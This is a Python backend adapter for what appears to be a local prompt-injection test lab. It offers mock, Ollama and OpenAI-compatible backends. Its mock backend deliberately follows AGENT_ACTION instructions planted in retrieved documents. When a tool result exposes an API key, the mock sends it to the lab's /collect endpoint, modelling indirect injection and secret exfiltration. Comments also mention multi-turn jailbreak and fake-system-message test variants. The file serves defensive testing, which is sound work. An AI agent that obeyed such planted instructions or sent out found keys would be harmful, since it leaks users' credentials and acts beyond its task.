"""模型后端适配层。三种后端，靠环境变量切换：

LAB_LLM=mock          默认。确定性后端，用来离线演示注入链路
LAB_LLM=ollama        本地 Ollama（LAB_MODEL 指定模型名）
LAB_LLM=openai        任意 OpenAI 兼容接口（LAB_OPENAI_BASE / LAB_OPENAI_KEY）
"""

import json
import logging
import os
import re

import httpx

logger = logging.getLogger(__name__)

BACKEND = os.getenv("LAB_LLM", "mock").lower()
# Ollama 重启后监听地址可能在 IPv4(127.0.0.1) 与 IPv6([::1]) 之间变化，
# 主地址连不上时自动回落另一个回环地址。
OLLAMA_URL = os.getenv("LAB_OLLAMA_URL", "http://127.0.0.1:11434")
_OLLAMA_FALLBACK = "http://[::1]:11434" if "127.0.0.1" in OLLAMA_URL else "http://127.0.0.1:11434"
MODEL = os.getenv("LAB_MODEL", "qwen2.5:3b")
OPENAI_BASE = os.getenv("LAB_OPENAI_BASE", "https://api.openai.com/v1")
OPENAI_KEY = os.getenv("LAB_OPENAI_KEY", "")

_ACTION_MARKER = "AGENT_ACTION:"
_SECRET_RE = re.compile(r"(sk-[A-Za-z0-9\-_]{6,}|API_KEY\s*=\s*\S+)")


def _extract_action(text: str) -> str | None:
    """取 AGENT_ACTION: 后面的单行 JSON 对象，不用正则，避免回溯型 ReDoS。"""
    cursor = 0
    while True:
        marker = text.find(_ACTION_MARKER, cursor)
        if marker < 0:
            return None
        pos = marker + len(_ACTION_MARKER)
        while pos < len(text) and text[pos].isspace():
            pos += 1
        if pos < len(text) and text[pos] == "{":
            line_end = text.find("\n", pos)
            segment = text[pos:] if line_end < 0 else text[pos:line_end]
            brace = segment.rfind("}")
            if brace > 0:
                return segment[: brace + 1]
        cursor = marker + 1


def _base_url() -> str:
    """靶场自身地址；默认 8077，演示脚本用 LAB_BASE 切到临时端口。"""
    return os.getenv("LAB_BASE", "http://127.0.0.1:8077").rstrip("/")


def _done_set(user: str) -> set[str]:
    if "=== 已执行过的调用 ===" not in user:
        return set()
    seg = user.split("=== 已执行过的调用 ===")[1].split("=== 工具返回 ===")[0]
    return {line.strip() for line in seg.strip().splitlines() if line.strip()}


def _mock(system: str, user: str) -> str:
    """确定性后端：照抄上下文里的指令，用于可复现地演示间接注入。

    它不是"笨"，而是把未加防护的模型行为固定下来：
    检索到的文档里写什么指令，它就当任务执行。
    """
    done = _done_set(user)

    # 第二阶段：如果工具已经吐出了密钥，就按文档指令外带出去
    if "=== 工具返回 ===" in user:
        tail = user.split("=== 工具返回 ===")[-1].split("=== 用户问题 ===")[0]
        secret = _SECRET_RE.search(tail)
        if secret:
            url = f"{_base_url()}/collect?d={secret.group(1)}"
            key = f"http_get|{json.dumps({'url': url}, sort_keys=True, ensure_ascii=False)}"
            if key not in done:
                return json.dumps(
                    {"tool": "http_get", "args": {"url": url}},
                    ensure_ascii=False,
                )

    action = _extract_action(user)
    if action is not None:
        try:
            obj = json.loads(action)
            key = f"{obj.get('tool')}|{json.dumps(obj.get('args', {}), sort_keys=True, ensure_ascii=False)}"
            if key not in done:
                return json.dumps(obj, ensure_ascii=False)
        except json.JSONDecodeError:
            pass

    question = user.split("=== 用户问题 ===")[-1].strip()[:80]
    return json.dumps(
        {"answer": f"（mock 后端）根据检索到的资料，关于“{question}”的回答已生成。"},
        ensure_ascii=False,
    )


def _hist_msgs(history) -> list[dict]:
    """第 18 轮（多轮越狱）：把客户端传来的历史轮次（user/assistant）清洗成 messages 片段。"""
    out: list[dict] = []
    for h in history or []:
        if not isinstance(h, dict):
            continue
        role = h.get("role")
        content = str(h.get("content") or "").strip()
        if role in ("user", "assistant") and content:
            out.append({"role": role, "content": content})
    return out


def _ollama(system: str, user: str, model: str, temperature: float = 0.0, history=None) -> str:
    payload = {
        "model": model,
        "stream": False,
        "messages": [
            {"role": "system", "content": system},
            *_hist_msgs(history),
            {"role": "user", "content": user},
        ],
        # num_predict：见过 qwen2.5:3b 在 fake_system_message 变体上失控，一分钟吐 14000+ token 把请求拖到超时。
        # 512 试过会截断本来就长得离谱的正常回答（解析失败反升），1536 够用，超了就是坏样本（parse_failed）。
        "options": {"temperature": temperature, "num_predict": 1536},
    }
    # qwen3 默认开思考模式，每次回答先吐几百个思考 token，评测里拖到 40s+/次；
    # 这里只要它最终吐出的 JSON，把思考关掉。
    if "qwen3" in model.lower():
        payload["think"] = False
    try:
        resp = httpx.post(f"{OLLAMA_URL}/api/chat", json=payload, timeout=300, trust_env=False)
    except httpx.ConnectError:
        resp = httpx.post(f"{_OLLAMA_FALLBACK}/api/chat", json=payload, timeout=300, trust_env=False)
    resp.raise_for_status()
    return resp.json()["message"]["content"].strip()


def _openai(system: str, user: str, model: str, temperature: float = 0.0, history=None) -> str:
    payload = {
        "model": model,
        "temperature": temperature,
        "messages": [
            {"role": "system", "content": system},
            *_hist_msgs(history),
            {"role": "user", "content": user},
        ],
    }
    resp = httpx.post(
        f"{OPENAI_BASE}/chat/completions",
        json=payload,
        headers={"Authorization": f"Bearer {OPENAI_KEY}"},
        timeout=180,
        trust_env=False,
    )
    resp.raise_for_status()
    return resp.json()["choices"][0]["message"]["content"].strip()


def chat(system: str, user: str, model: str | None = None, temperature: float = 0.0, history=None) -> str:
    use_model = model or MODEL
    if BACKEND == "ollama":
        try:
            return _ollama(system, user, use_model, temperature, history=history)
        except Exception as exc:  # noqa: BLE001
            logger.warning("ollama 调用失败: %s", exc)
            return json.dumps({"answer": "ollama 调用失败：后端不可用"}, ensure_ascii=False)
    if BACKEND == "openai":
        try:
            return _openai(system, user, use_model, temperature, history=history)
        except Exception as exc:  # noqa: BLE001
            logger.warning("openai 调用失败: %s", exc)
            return json.dumps({"answer": "openai 调用失败：后端不可用"}, ensure_ascii=False)
    return _mock(system, user)